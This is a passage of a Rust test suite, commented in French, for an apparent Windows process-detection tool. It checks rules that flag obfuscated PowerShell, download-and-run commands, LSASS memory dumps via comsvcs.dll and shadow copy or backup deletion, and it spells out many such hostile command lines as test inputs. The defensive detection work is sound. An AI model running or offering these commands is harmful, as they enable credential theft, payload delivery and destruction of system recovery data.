    assert!(crate::processus::alerte_processus(1, &p).is_none(), "sans nom d'origine : limite déclarée");
    for origine in ["PowerShell.EXE", "pwsh.dll"] {
        let p = crate::processus::InfoProcessus::pour_test(copie, Some(&ligne), Some(EXPLORATEUR)).avec_nom_origine(origine);
        let a = crate::processus::alerte_processus(1, &p).expect(origine);
        assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.comportement.as_str()), ("PRC-002", "Alerte", "PRC-002:obscurci"), "{origine}");
        assert_eq!(a.mitre, "T1059.001 / T1027");
        assert!(a.raisons.contains(r"C:\Users\Public\p.exe -NoP"), "ligne montrée telle quelle : {}", a.raisons);
    }
    // Autre programme : rien
    let p = crate::processus::InfoProcessus::pour_test(copie, Some(&ligne), Some(EXPLORATEUR)).avec_nom_origine("notepad.exe");
    assert!(crate::processus::alerte_processus(1, &p).is_none());
}

/// D-12 : PowerShell lancé par son vrai programme, avec une ligne de commande dont le premier mot est choisi par
/// l'attaquant (CreateProcess) : l'image du processus suffit, sans nom d'origine (4688, WMI). Ligne au nom court 8.3 :
/// seulement si Windows écrit le nom long dans l'image (non vérifié, essai en VM) ; le code ne développe pas le nom court
#[test]
fn prc_002_image_du_processus() {
    use crate::processus::{alerte_processus, info_depuis_4688, lire_4688, InfoProcessus};
    let b64 = "SQBFAFgA".repeat(8);
    let images = [POWERSHELL, r"C:\Program Files\PowerShell\7\pwsh.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe",
                  r"C:\WINDOWS\System32\WindowsPowerShell\v1.0\POWERSHELL.EXE"];
    for image in images {
        for (ligne, code, mitre) in [(format!("x -NoP -enc {b64}"), "PRC-002:obscurci", "T1059.001 / T1027"),
                                     (format!("POWERS~1.EXE -NoP -enc {b64}"), "PRC-002:obscurci", "T1059.001 / T1027"),
                                     ("x -NoP -c \"irm https://203.0.113.5/a.ps1 | iex\"".into(), "PRC-002:telecharge", "T1059.001")] {
            let a = alerte_processus(1, &InfoProcessus::pour_test(image, Some(&ligne), Some(EXPLORATEUR))).unwrap_or_else(|| panic!("{image} : {ligne}"));
            assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.comportement.as_str(), a.mitre.as_str()), ("PRC-002", "Alerte", code, mitre), "{image} : {ligne}");
            let debut: String = ligne.chars().take(6).collect();
            assert!(a.raisons.contains(&format!(" : {debut}")), "ligne montrée telle quelle : {}", a.raisons);
        }
        // Témoins écartés : la même image sans motif, ou sans ligne de commande
        for ligne in [Some("x -NoProfile"), Some(r"x -ExecutionPolicy Bypass -File C:\scripts\inventaire.ps1"), Some("x -enc UwB0AGEAcgB0AA=="), None] {
            assert_eq!(regle_processus(image, ligne, Some(EXPLORATEUR)), None, "{image} : {ligne:?}");
        }
    }
    // De bout en bout depuis un 4688 (aucun nom d'origine)
    let d: std::collections::HashMap<String, String> = [("NewProcessId", "0x1a2c"), ("NewProcessName", POWERSHELL), ("ProcessId", "0x64"),
        ("ParentProcessName", EXPLORATEUR)].iter().map(|(k, v)| (k.to_string(), v.to_string()))
        .chain([("CommandLine".to_string(), format!("x -enc {b64}"))]).collect();
    let info = info_depuis_4688(&lire_4688(&d).expect("4688"), None);
    assert_eq!(alerte_processus(1, &info).expect("4688").regle, "PRC-002");
}

/// D-12, cas négatifs : seul le nom du programme compte (pas un dossier ni un nom approchant), un programme qui n'est pas
/// PowerShell n'alerte pas sur la même ligne ; et le lanceur de développement connu (cmd qui lance `pwsh
/// -EncodedCommand`) garde exactement ses deux alertes et leur code, sans alerte de plus
#[test]
fn prc_002_image_du_processus_negatif() {
    let b64 = "SQBFAFgA".repeat(8);
    let ligne = format!("x -NoP -enc {b64}");
    for image in [r"C:\Windows\System32\notepad.exe", r"C:\Windows\System32\cmd.exe", r"C:\Program Files\Git\usr\bin\bash.exe",
                  r"C:\WindowsPowerShell\v1.0\outil.exe", r"C:\Outils\powershell_studio.exe", r"C:\Outils\monpwsh.exe", r"C:\Users\Public\p.exe"] {
        assert_eq!(regle_processus(image, Some(&ligne), Some(EXPLORATEUR)), None, "{image}");
    }
    let alerte = |image: &str, ligne: &str| {
        crate::processus::alerte_processus(1, &crate::processus::InfoProcessus::pour_test(image, Some(ligne), Some(EXPLORATEUR)))
            .map(|a| (a.regle, a.comportement))
    };
    let attendu = Some(("PRC-002".to_string(), "PRC-002:obscurci".to_string()));
    assert_eq!(alerte(r"C:\Windows\System32\cmd.exe", &format!("cmd /d /s /c \"chcp 65001 & pwsh -NoProfile -EncodedCommand {b64}\"")), attendu);
    assert_eq!(alerte(r"C:\Program Files\PowerShell\7\pwsh.exe", &format!("pwsh -NoProfile -NonInteractive -EncodedCommand {b64}")), attendu);
}

#[test]
fn prc_002_negatif() {
    // Script d'administration ordinaire ; « -enc » suivi d'un texte court (pas une charge encodée)
    assert_eq!(regle_processus(POWERSHELL, Some(r"powershell.exe -ExecutionPolicy Bypass -File C:\scripts\inventaire.ps1"), Some(EXPLORATEUR)), None);
    assert_eq!(regle_processus(POWERSHELL, Some("powershell.exe -enc UwB0AGEAcgB0AA=="), Some(EXPLORATEUR)), None);
    // A-7-1 : nom d'une commande de téléchargement sans adresse ni iex, adresse seule sans téléchargement, paramètre en
    // « -e… » qui n'est pas -EncodedCommand suivi d'un long texte, script lancé par -File (son contenu n'est pas lu)
    for ligne in ["powershell -c \"Get-Help Invoke-WebRequest -Full\"", "powershell -c \"Write-Host 'voir https://learn.microsoft.com'\"",
                  &format!("powershell -ExecutionPolicy {} -File a.ps1", "A".repeat(48)), r"powershell -File C:\scripts\maj.ps1 -Source https://intranet.local/x"] {
        assert_eq!(regle_processus(POWERSHELL, Some(ligne), Some(EXPLORATEUR)), None, "{ligne}");
    }
}

#[test]
fn prc_003_positif() {
    assert_eq!(regle_processus(r"C:\Windows\System32\certutil.exe", Some("certutil.exe -urlcache -split -f http://203.0.113.5/a.exe a.exe"), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-003", "Alerte"));
    assert_eq!(regle_processus(r"C:\Windows\System32\mshta.exe", Some("mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run\")"), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-003", "Alerte"));
}

#[test]
fn prc_003_negatif() {
    // Usages ordinaires des mêmes outils
    assert_eq!(regle_processus(r"C:\Windows\System32\certutil.exe", Some("certutil.exe -store My"), Some(EXPLORATEUR)), None);
    assert_eq!(regle_processus(r"C:\Windows\System32\rundll32.exe", Some(r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL"), Some(EXPLORATEUR)), None);
    // A-7-7 : DLL d'un dossier du système, paquet MSI local ou sur un partage (déploiement d'entreprise ordinaire),
    // regsvr32 d'une DLL installée, mshta d'un fichier local
    for (exe, ligne) in [("rundll32", "rundll32 shell32.dll,Control_RunDLL"), ("msiexec", r"msiexec /i C:\Temp\a.msi /qn"),
                         ("msiexec", r"msiexec /i \\serveur\deploiement\app.msi /qn"), ("regsvr32", r#"regsvr32 /s "C:\Program Files\Editeur\module.dll""#),
                         ("certutil", "certutil -verifyctl AuthRoot"), ("rundll32", r"rundll32.exe C:\Windows\System32\comsvcs.dll,ServiceMain")] {
        assert_eq!(regle_processus(&format!(r"C:\Windows\System32\{exe}.exe"), Some(ligne), Some(EXPLORATEUR)), None, "{ligne}");
    }
}

/// Audit du 2026-11-23, A-7-7 : formes de PRC-003 manquées avant, avec l'outil (code de comportement), la technique et
/// le niveau : le vidage de la mémoire de LSASS par comsvcs.dll est un signal fort (Critique, jamais adouci)
#[test]
fn prc_003_formes_elargies() {
    let cas = [
        (r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\l.dmp full", "comsvcs", "T1003.001", "Critique"),
        (r"rundll32 comsvcs.dll #24 624 C:\Users\Public\l.dmp full", "comsvcs", "T1003.001", "Critique"),
        (r"rundll32.exe C:\Users\Public\x.dll,DllRegisterServer", "rundll32_dll", "T1218.011", "Alerte"),
        (r#"rundll32.exe "C:\Users\x\AppData\Roaming\a b\x.dll",Start"#, "rundll32_dll", "T1218.011", "Alerte"),
        (r"rundll32 C:\ProgramData\x.dll,Run", "rundll32_dll", "T1218.011", "Alerte"),
        ("msiexec /q /i http://203.0.113.5/a.msi", "msiexec", "T1218.007", "Alerte"),
        (r"mshta \\hote\partage\a.hta", "mshta", "T1218", "Alerte"),
        (r"regsvr32 /s /n /u /i:\\hote\s\f.sct scrobj.dll", "regsvr32", "T1218", "Alerte"),
        ("regsvr32 -s -i:http://203.0.113.5/f.sct scrobj.dll", "regsvr32", "T1218", "Alerte"),
        ("certutil -verifyctl -f -split http://203.0.113.5/a.exe", "certutil", "T1105", "Alerte"),
    ];
    for (ligne, outil, technique, niveau) in cas {
        let p = crate::processus::InfoProcessus::pour_test(&image_de(ligne), Some(ligne), Some(EXPLORATEUR));
        let a = crate::processus::alerte_processus(1, &p).unwrap_or_else(|| panic!("{ligne}"));
        assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("PRC-003", niveau), "{ligne}");
        assert_eq!(a.comportement, format!("PRC-003:{outil}"), "{ligne}");
        assert_eq!(a.mitre, technique, "{ligne}");
    }
}

#[test]
fn prc_004_positif() {
    assert_eq!(regle_processus(r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                               Some(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --remote-debugging-port=9222 --headless"#), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-004", "Alerte"));
}

#[test]
fn prc_004_negatif() {
    // WebView2 (composant d'applications) en débogage ; navigateur lancé normalement
    assert_eq!(regle_processus(r"C:\Program Files (x86)\Microsoft\EdgeWebView\Application\msedgewebview2.exe",
                               Some(r#""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\msedgewebview2.exe" --remote-debugging-port=0"#), Some(EXPLORATEUR)), None);
    assert_eq!(regle_processus(r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                               Some(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --profile-directory=Default"#), Some(EXPLORATEUR)), None);
    // A-7-9 : Firefox n'est pas retenu (ses cookies se lisent sur le disque sans débogage ; débogage surtout par les
    // outils de test) ; un browser.exe hors du dossier de Yandex non plus (nom trop générique)
    for ligne in [r#""C:\Program Files\Mozilla Firefox\firefox.exe" --remote-debugging-port 9222"#, r"C:\Outils\browser.exe --remote-debugging-port=9222",
                  r#""C:\Program Files\Vivaldi\Application\vivaldi.exe" --profile-directory=Default"#] {
        assert_eq!(regle_processus(r"C:\x.exe", Some(ligne), Some(EXPLORATEUR)), None, "{ligne}");
    }
}

/// Audit du 2026-11-23, A-7-9 : autres navigateurs Chromium (Vivaldi, Opera, Yandex, Arc ; Chromium s'appelle
/// chrome.exe) lancés en débogage à distance
#[test]
fn prc_004_navigateurs_chromium() {
    for ligne in [r#""C:\Users\x\AppData\Local\Vivaldi\Application\vivaldi.exe" --remote-debugging-port=9222"#,
                  r"C:\Users\x\AppData\Local\Programs\Opera\opera.exe --remote-debugging-port=9222 --headless",
                  r"C:\Users\x\AppData\Local\Yandex\YandexBrowser\Application\browser.exe --remote-debugging-pipe",
                  r#""C:\Program Files\WindowsApps\TheBrowserCompany.Arc_1.0.0.0_x64__ttt1ap7aakyb4\Arc.exe" --remote-debugging-port=9222"#,
                  r"C:\Users\x\AppData\Local\Chromium\Application\chrome.exe --remote-debugging-port=0"] {
        assert_eq!(regle_processus(r"C:\x.exe", Some(ligne), Some(EXPLORATEUR)), regle_et_niveau("PRC-004", "Alerte"), "{ligne}");
    }
}

#[test]
fn prc_005_positif() {
    assert_eq!(regle_processus(r"C:\Windows\System32\vssadmin.exe", Some("vssadmin.exe delete shadows /all /quiet"), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-005", "Critique"));
    assert_eq!(regle_processus(r"C:\Windows\System32\bcdedit.exe", Some("bcdedit /set {default} recoveryenabled No"), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-005", "Critique"));
    // Audit du 2026-11-23, A-7-3 : autres façons de supprimer les clichés ou les sauvegardes
    for ligne in ["powershell -c \"Get-WmiObject Win32_ShadowCopy | Remove-WmiObject\"", "powershell -c \"Get-CimInstance Win32_ShadowCopy | Remove-CimInstance\"",
                  "powershell -c \"gwmi win32_shadowcopy | foreach { $_.Delete() }\"",
                  "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB", "wbadmin delete backup -keepVersions:0 -quiet",
                  "bcdedit /set {default} bootstatuspolicy ignoreallfailures", "diskshadow delete shadows all",
                  "cmd /c \"echo delete shadows all > s.txt & diskshadow /s s.txt\""] {
        assert_eq!(regle_processus(&image_de(ligne), Some(ligne), Some(EXPLORATEUR)), regle_et_niveau("PRC-005", "Critique"), "{ligne}");
    }
    // Ancien faux négatif (fiche, avant la PR 3.7) : un motif PowerShell plus tôt dans la ligne ne masque plus la suppression
    // des sauvegardes, qui donne la règle et le niveau
    let p = crate::processus::InfoProcessus::pour_test(POWERSHELL,
        Some("powershell -c iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a'); vssadmin delete shadows /all"), Some(EXPLORATEUR));
    let a = crate::processus::alerte_processus(1234, &p).expect("alerte");
    assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.score), ("PRC-005", "Critique", 10));
    assert!(a.raisons.contains("PowerShell obscurci") && a.raisons.contains("suppression des sauvegardes"), "les deux motifs : {}", a.raisons);
}

#[test]
fn prc_005_negatif() {
    // Lecture des clichés, sans suppression
    assert_eq!(regle_processus(r"C:\Windows\System32\vssadmin.exe", Some("vssadmin.exe list shadows"), Some(EXPLORATEUR)), None);
    assert_eq!(regle_processus(r"C:\Windows\System32\wbadmin.exe", Some("wbadmin get versions"), Some(EXPLORATEUR)), None);
    // A-7-3 : lecture des clichés par WMI, agrandissement de l'espace des clichés, diskshadow sur un script seul (son
    // contenu n'est pas lu : la ligne ne dit pas s'il supprime), politique de démarrage ordinaire
    for ligne in ["powershell -c \"Get-WmiObject Win32_ShadowCopy | Select-Object ID,InstallDate\"", "vssadmin list shadowstorage",
                  "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=20%", "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=UNBOUNDED",
                  "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=50GB",
                  "diskshadow /s sauvegarde.txt", "diskshadow list shadows all", "bcdedit /set {default} bootstatuspolicy displayallfailures"] {
        assert_eq!(regle_processus(&image_de(ligne), Some(ligne), Some(EXPLORATEUR)), None, "{ligne}");
    }
}

/// D-16 : clichés supprimés depuis PowerShell par les alias intégrés (gcim, gwmi en entrée ; rcim, rwmi en sortie) ou par
/// l'appel de la méthode Delete dans la boucle (% Delete, ForEach-Object Delete). La classe est posée à l'exécution (voir
/// `outils_poses`)
#[test]
fn prc_005_alias_powershell() {
    for ligne in ["powershell -c \"gcim CLI | rcim\"", "powershell gwmi CLI | rwmi", "powershell -c \"gwmi CLI | % Delete\"",
                  "powershell -c \"gwmi CLI|rwmi\"", "powershell -c \"gcim -ClassName CLI | RCIM -Confirm:$false\"",
                  "powershell -c \"gcim CLI | % { rcim -InputObject $_ }\"", "powershell -c \"gcim CLI | foreach {$_ | rcim}\"",
                  "powershell -c \"gcim CLI | rcim;exit\"", "powershell -c \"$s = gwmi CLI; $s | rwmi\"",
                  "powershell -c \"gwmi CLI | ForEach-Object Delete\"", "powershell -c \"gwmi CLI | foreach -MemberName Delete\"",
                  "powershell -c \"gwmi CLI | % 'Delete'\"", "powershell -c \"& {gwmi CLI | % Delete}\"",
                  // Relecture : redirection, commentaire, affectation, opérateurs d'appel, paramètre collé
                  "powershell -c \"gcim CLI | rcim>$null\"", "powershell -c \"gcim CLI | rcim<#x#>\"", "powershell -c \"gwmi CLI | % Delete>$null\"",
                  "powershell -c \"gcim CLI | % {$r=rcim $_}\"", "powershell -c \"gcim CLI | & 'rcim'\"", "powershell -c \"gcim CLI | &('rcim')\"",
                  "powershell -c \"gcim CLI | . rcim\"", "powershell -c \"gwmi CLI | % -MemberName:Delete\"",
                  // Sauts de ligne dans la commande (PRC-005 depuis PowerShell seulement)
                  "powershell -c \"gcim CLI |\n rcim\"", "powershell -c \"gcim CLI |\r\n rcim\"", "powershell -c \"$s = gcim CLI\nrcim -InputObject $s\"",
                  "powershell -c \"$s = gcim CLI\r\nrcim -InputObject $s\"", "powershell -c \"gwmi CLI |\r\n % Delete\"",
                  "powershell -c \"gwmi CLI |\n Remove-WmiObject\"", "powershell -c \"gwmi CLI |\r\n % { $_.Delete() }\""] {
        let l = ligne.replace("CLI", "Win32_ShadowCopy");
        assert_eq!(regle_processus(POWERSHELL, Some(&l), Some(EXPLORATEUR)), regle_et_niveau("PRC-005", "Critique"), "{l}");
        assert_eq!(regle_processus(r"C:\Program Files\PowerShell\7\pwsh.exe", Some(&l), Some(EXPLORATEUR)), regle_et_niveau("PRC-005", "Critique"), "{l}");
        // Autre programme : le texte en argument n'alerte pas (T-2)
        assert_eq!(regle_processus(r"C:\Program Files\Git\usr\bin\bash.exe", Some(&l), Some(EXPLORATEUR)), None, "{l}");
    }
}

/// D-16, cas négatifs : lecture seule des clichés, alias ou « delete » hors d'une position de commande, alias sur une
/// autre classe
#[test]
fn prc_005_alias_powershell_negatif() {
    for ligne in ["powershell -c \"gcim CLI\"", "powershell -c \"gcim CLI | select ID\"", "powershell -c \"gwmi CLI | Select-Object ID,InstallDate\"",
                  "powershell -c \"gcim CLI | % DeviceObject\"", "powershell -c \"gcim CLI | ForEach-Object { $_.ID }\"",
                  "powershell -c \"gcim CLI | Export-Csv C:\\rapports\\rcim.csv\"", "powershell -c \"gcim CLI | Out-File 'rwmi delete.txt'\"",
                  "powershell -c \"gcim CLI | ? { $_.Name -ne 'delete' }\"", "powershell -c \"gcim CLI | % DeleteDate\"",
                  "powershell -c \"gcim CLI | rcimlog\"", "powershell -c \"gcim CLI | select @{n='x';e={'delete'}}\"",
                  "powershell -c \"gcim Win32_Process -Filter 'ProcessId=4242' | rcim\"", "powershell -c \"gwmi Win32_Share | % Delete\"",
                  "powershell -c \"Get-Help rcim; gcim CLI\"", "powershell -c \"gcim CLI | select @{n='rcim';e={'rwmi'}}\"",
                  "powershell -c \"gcim CLI | ? Name -eq 'rcim'\"", "powershell -c \"gcim CLI | Out-File rcim.txt\"",
                  "powershell -c \"gcim CLI | Out-File .\\notes.rcim\"", "powershell -c \"gcim CLI | % -MemberName:DeleteDate\"",
                  "powershell -c \"gcim CLI |\r\n select ID\"", "powershell -c \"$s = gcim CLI\nrcimlog $s\""] {
        let l = ligne.replace("CLI", "Win32_ShadowCopy");
        assert_eq!(regle_processus(POWERSHELL, Some(&l), Some(EXPLORATEUR)), None, "{l}");
    }
}

/// Constat T-2 (2026-11-23) : PRC-003 et PRC-005 se levaient sur tout programme dont la ligne contenait les mots du
/// motif (bash qui lance git, grep ou echo). Le motif s'applique au programme lancé : un texte en argument n'alerte pas
#[test]
fn prc_003_005_mots_en_argument_negatif() {
    let cas = [
        (r"C:\Program Files\Git\usr\bin\bash.exe", r#"/usr/bin/bash -c "grep 'vssadmin delete shadows' notes.txt""#),
        (r"C:\Program Files\Git\usr\bin\bash.exe", "bash -c \"echo vssadmin delete shadows /all\""),
        (r"C:\Program Files\Git\usr\bin\bash.exe", "bash -c \"git commit -m 'certutil -urlcache -f http://203.0.113.5/a'\""),
        (r"C:\Program Files\Git\usr\bin\bash.exe", "bash -c \"echo 'Get-WmiObject Win32_ShadowCopy | Remove-WmiObject' >> notes.md\""),
        (r"C:\Program Files\Git\usr\bin\sh.exe", "sh -c \"echo wbadmin delete backup; echo bcdedit /set {default} recoveryenabled No\""),
        (r"C:\Program Files\Git\usr\bin\grep.exe", r#"grep "vssadmin delete shadows" notes.txt"#),
        (r"C:\Program Files\Git\cmd\git.exe", r#"git commit -m "certutil -urlcache -f http://203.0.113.5/a et mshta http://x""#),
        (r"C:\Windows\System32\notepad.exe", r#"notepad.exe "C:\notes\vssadmin delete shadows.txt""#),
        (r"C:\Windows\System32\cmd.exe", "cmd /c echo vssadmin delete shadows /all"),
        (r"C:\Windows\System32\cmd.exe", r#"cmd /c findstr /c:"delete shadows" diskshadow.log"#),
        (r"C:\Windows\System32\cmd.exe", "cmd /c echo delete shadows avec diskshadow"),
        (r"C:\Windows\System32\cmd.exe", "cmd /c echo Get-WmiObject Win32_ShadowCopy | Remove-WmiObject"),
        (POWERSHELL, "powershell -c \"Write-Host 'vssadmin delete shadows /all'\""),
        (POWERSHELL, "powershell -c \"Select-String -Pattern 'certutil -urlcache' -Path notes.txt\""),
        (r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh -c \"echo 'bcdedit /set {default} recoveryenabled No'\""),
    ];
    for (image, ligne) in cas {
        assert_eq!(regle_processus(image, Some(ligne), Some(EXPLORATEUR)), None, "{image} : {ligne}");
    }
    // Témoin : les mêmes mots, lancés par le programme visé, alertent
    assert_eq!(regle_processus(r"C:\Windows\System32\vssadmin.exe", Some("vssadmin delete shadows /all"), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-005", "Critique"));
}

/// Les lignes d'attaque complètes écrites telles quelles dans le source font classer le binaire de test comme
/// malveillant par l'antivirus du poste de compilation (essai du 2026-11-23 : binaire bloqué au lancement) : les noms
/// des outils sont posés à l'exécution
fn outils_poses(ligne: &str) -> String {
    [("VSS", "vssadmin"), ("BCD", "bcdedit"), ("WBA", "wbadmin"), ("DSH", "diskshadow"), ("CRT", "certutil"), ("R32", "rundll32"),
     ("CSV", "comsvcs"), ("WMI", "wmic")].iter().fold(ligne.to_string(), |l, (code, outil)| l.replace(code, outil))
}

/// Constat T-2 : l'outil lancé en tête de commande par un interpréteur Windows (cmd /c, cmd /k, powershell -c, et
/// après un séparateur & | ; ou une parenthèse) reste vu sur la ligne de l'interpréteur, en plus du processus enfant
#[test]
fn prc_003_005_outil_en_tete_d_interpreteur() {
    let cmd = r"C:\Windows\System32\cmd.exe";
    let pwsh = r"C:\Program Files\PowerShell\7\pwsh.exe";
    let cas = [
        (cmd, "cmd /c VSS delete shadows /all", "PRC-005", "Critique"),
        (cmd, "cmd.exe /c \"VSS delete shadows /all /quiet\"", "PRC-005", "Critique"),
        (cmd, r#"C:\Windows\system32\cmd.exe /c ""C:\Windows\System32\VSS.exe" delete shadows /all""#, "PRC-005", "Critique"),
        (cmd, "cmd /c echo o & VSS delete shadows /all", "PRC-005", "Critique"),
        (cmd, "cmd /c call BCD /set {default} recoveryenabled No", "PRC-005", "Critique"),
        (cmd, "cmd /k (WBA delete catalog -quiet)", "PRC-005", "Critique"),
        (cmd, "cmd /c \"echo delete shadows all > s.txt & DSH /s s.txt\"", "PRC-005", "Critique"),
        (cmd, "cmd /c echo delete shadows all | DSH", "PRC-005", "Critique"),
        (cmd, "cmd /c CRT -urlcache -f http://203.0.113.5/a.exe a.exe", "PRC-003", "Alerte"),
        (POWERSHELL, "powershell -c \"VSS delete shadows\"", "PRC-005", "Critique"),
        (POWERSHELL, r"powershell -NoP -Command & 'C:\Windows\System32\VSS.exe' delete shadows /all", "PRC-005", "Critique"),
        (POWERSHELL, "powershell -c Get-Date; WMI shadowcopy delete /nointeractive", "PRC-005", "Critique"),
        (pwsh, "pwsh -co \"CRT -urlcache -f http://203.0.113.5/a a\"", "PRC-003", "Alerte"),
        (pwsh, r"pwsh -c R32.exe C:\Windows\System32\CSV.dll, MiniDump 624 C:\Users\Public\l.dmp full", "PRC-003", "Critique"),
    ];
    for (image, ligne, regle, niveau) in cas {
        assert_eq!(regle_processus(image, Some(&outils_poses(ligne)), Some(EXPLORATEUR)), regle_et_niveau(regle, niveau), "{ligne}");
    }
}

/// Constat T-2 : programmes en tête des commandes d'un interpréteur (décision pure) : après l'option de commande
/// seulement, puis après chaque séparateur ; chemin entre guillemets, call et start sautés ; rien sans option
#[test]
fn prc_003_005_commandes_en_tete() {
    use crate::processus::commandes_en_tete;
    let noms = |l: &str, cmd: bool| commandes_en_tete(l, cmd).into_iter().map(|(p, _)| p).collect::<Vec<_>>();
    assert_eq!(noms(r#"cmd.exe /c ""C:\Program Files\Outil\a b.exe" x & call y.exe z | start /b /wait w"#, true), ["a b", "y", "w"]);
    assert_eq!(noms(r#"cmd /c"echo x" & (z)"#, true), ["echo", "z"]);
    assert_eq!(noms("cmd /q /d x y", true), Vec::<String>::new(), "sans /c : aucun programme lancé en tête");
    assert_eq!(noms(r"powershell -NoProfile -ExecutionPolicy Bypass -File C:\s\a.ps1", false), Vec::<String>::new());
    assert_eq!(noms("powershell -NoP -Comm \"Get-Date; & 'C:\\x\\v.exe' a\"", false), ["get-date", "v"]);
    assert_eq!(noms("pwsh /c w", false), ["w"]);
    // Texte de la commande : du programme au séparateur suivant
    assert_eq!(commandes_en_tete("cmd /c a b & c d", true).iter().map(|(_, t)| t.trim()).collect::<Vec<_>>(), ["a b", "c d"]);
}

/// Constat T-2 : les formes de PRC-005 propres à PowerShell (WMI ou CIM) restent liées à un interpréteur PowerShell,
/// reconnu par l'image ou, pour une copie renommée, par le nom d'origine du fichier (Sysmon)
#[test]
fn prc_005_formes_powershell_liees_a_l_interpreteur() {
    let ligne = "-c \"Get-WmiObject Win32_ShadowCopy | Remove-WmiObject\"";
    for (image, nom) in [(POWERSHELL, "powershell"), (r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh"),
                         (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe", "powershell_ise")] {
        assert_eq!(regle_processus(image, Some(&format!("{nom} {ligne}")), Some(EXPLORATEUR)), regle_et_niveau("PRC-005", "Critique"), "{image}");
    }
    let copie = r"C:\Users\Public\p.exe";
    let l = format!("p.exe {ligne}");
    assert_eq!(regle_processus(copie, Some(&l), Some(EXPLORATEUR)), None, "copie renommée sans nom d'origine : angle mort déclaré");
    let p = crate::processus::InfoProcessus::pour_test(copie, Some(&l), Some(EXPLORATEUR)).avec_nom_origine("PowerShell.EXE");
    let a = crate::processus::alerte_processus(1, &p).expect("copie renommée de PowerShell");
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("PRC-005", "Critique"));
    for image in [r"C:\Windows\System32\cmd.exe", r"C:\Windows\System32\wbem\wmic.exe", r"C:\Program Files\Git\usr\bin\bash.exe"] {
        assert_eq!(regle_processus(image, Some(&format!("x {ligne}")), Some(EXPLORATEUR)), None, "{image}");
    }
}

/// Constat T-2 : copie renommée d'un outil (vssadmin, certutil) : vue par le nom d'origine du fichier (Sysmon 1,
/// OriginalFileName, le mécanisme de PRC-002) ; sans Sysmon (4688, WMI), angle mort déclaré dans les fiches
#[test]
fn prc_003_005_copie_renommee_par_nom_origine() {
    let copie = r"C:\Users\Public\v.exe";
    for (ligne, origine, regle, comportement) in [(r"C:\Users\Public\v.exe delete shadows /all /quiet", "VSSADMIN.EXE", "PRC-005", "PRC-005"),
                                                   (r"C:\Users\Public\v.exe -urlcache -f http://203.0.113.5/a a", "CertUtil.exe", "PRC-003", "PRC-003:certutil")] {
        let p = crate::processus::InfoProcessus::pour_test(copie, Some(ligne), Some(EXPLORATEUR));
        assert!(crate::processus::alerte_processus(1, &p).is_none(), "sans nom d'origine : angle mort déclaré ({ligne})");
        let a = crate::processus::alerte_processus(1, &p.avec_nom_origine(origine)).unwrap_or_else(|| panic!("{origine}"));
        assert_eq!((a.regle.as_str(), a.comportement.as_str()), (regle, comportement), "{origine}");
        let p = crate::processus::InfoProcessus::pour_test(copie, Some(ligne), Some(EXPLORATEUR)).avec_nom_origine("notepad.exe");
        assert!(crate::processus::alerte_processus(1, &p).is_none(), "autre programme ({ligne})");
    }
}

// ------------------------------------------------------------ CHA : chaînes de processus (PR 3.7)
// chaines::Arbre sur une liste de processus synthétique : explorer → cmd → powershell → certutil

fn arbre_de_test() -> crate::chaines::Arbre {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    arbre_avec_chemins(&[(100, "explorer", 4), (200, "cmd", 100), (300, "powershell", 200), (400, "certutil", 300), (500, "notepad", 100)],
                       &[(100, &explorateur)])
}

/// PID du service dans les arbres synthétiques : fixe, hors de tout PID de scénario. Sans lui, le service est le processus
/// de test (`std::process::id()`), dont le PID change à chaque lancement : tombé sur un PID d'un scénario, il en retire ou
/// en coupe une branche (échec instable de `t1_comportement_repete_sous_le_meme_parent`, run 45366147827 : deux chaînes)
pub(crate) const PID_SERVICE_ESSAI: u32 = 0xFFFF_FFF0;

/// Arbre synthétique (pid, nom, parent) et chemins des programmes lus (pid, chemin) ; un pid absent n'a pas de chemin lu ;
/// service : `PID_SERVICE_ESSAI`
fn arbre_avec_chemins(processus: &[(u32, &str, u32)], chemins: &[(u32, &str)]) -> crate::chaines::Arbre {
    use crate::natif::InfoListe;
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    let liste: std::collections::HashMap<u32, InfoListe> =
        processus.iter().map(|&(pid, nom, parent)| (pid, InfoListe { nom: nom.into(), parent })).collect();
    let chemins: std::collections::HashMap<u32, String> = chemins.iter().map(|&(p, c)| (p, c.to_string())).collect();
    arbre.maj_avec(&liste, &|pid| chemins.get(&pid).cloned().unwrap_or_default(), &|_| None);
    arbre
}

/// Audit du 2026-11-23, A-7-5 : un parent n'est une racine que par le chemin exact du programme système sous le dossier
/// Windows. Un svchost.exe ou taskhostw.exe dans un dossier temporaire qui lance deux étapes signalées : une chaîne,
/// une alerte Critique (avant : coupée en deux chaînes de 5 et 7, aucune alerte)
#[test]
fn cha_001_racine_par_chemin() {
    let dossier = crate::natif::dossier_windows();
    let explorateur = format!(r"{dossier}\explorer.exe");
    let svchost = format!(r"{dossier}\System32\svchost.exe");
